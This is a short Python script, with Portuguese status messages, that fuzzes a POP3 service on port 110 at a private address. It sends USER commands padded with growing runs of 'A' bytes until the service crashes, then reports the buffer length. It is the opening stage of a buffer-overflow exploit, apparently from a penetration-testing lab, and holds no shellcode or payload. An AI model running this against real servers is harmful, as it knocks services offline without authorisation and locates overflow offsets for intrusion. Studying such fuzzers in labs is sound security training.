import socket
import time

target = "192.168.0.15"
port = 110

buffer = b"A" * 100
step = 100

while True:
    try:
        print(f"[*] Testando com {len(buffer)} bytes")

        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(5)
        s.connect((target, port))

        banner = s.recv(1024)
        if not banner:
            print("[!] Sem banner. Serviço pode ter crashado.")
            break

        s.send(b"USER " + buffer + b"\r\n")
        response = s.recv(1024)

        if not response:
                print("[!] Sem resposta no USER. Possível crash.")

        s.close()

        buffer += b"A" * step
        time.sleep(1)

    except Exception as e:
        print(f"[!] Exceção detectada. Possível crash em {len(buffer)} bytes")
        print("Erro:", e)
        break
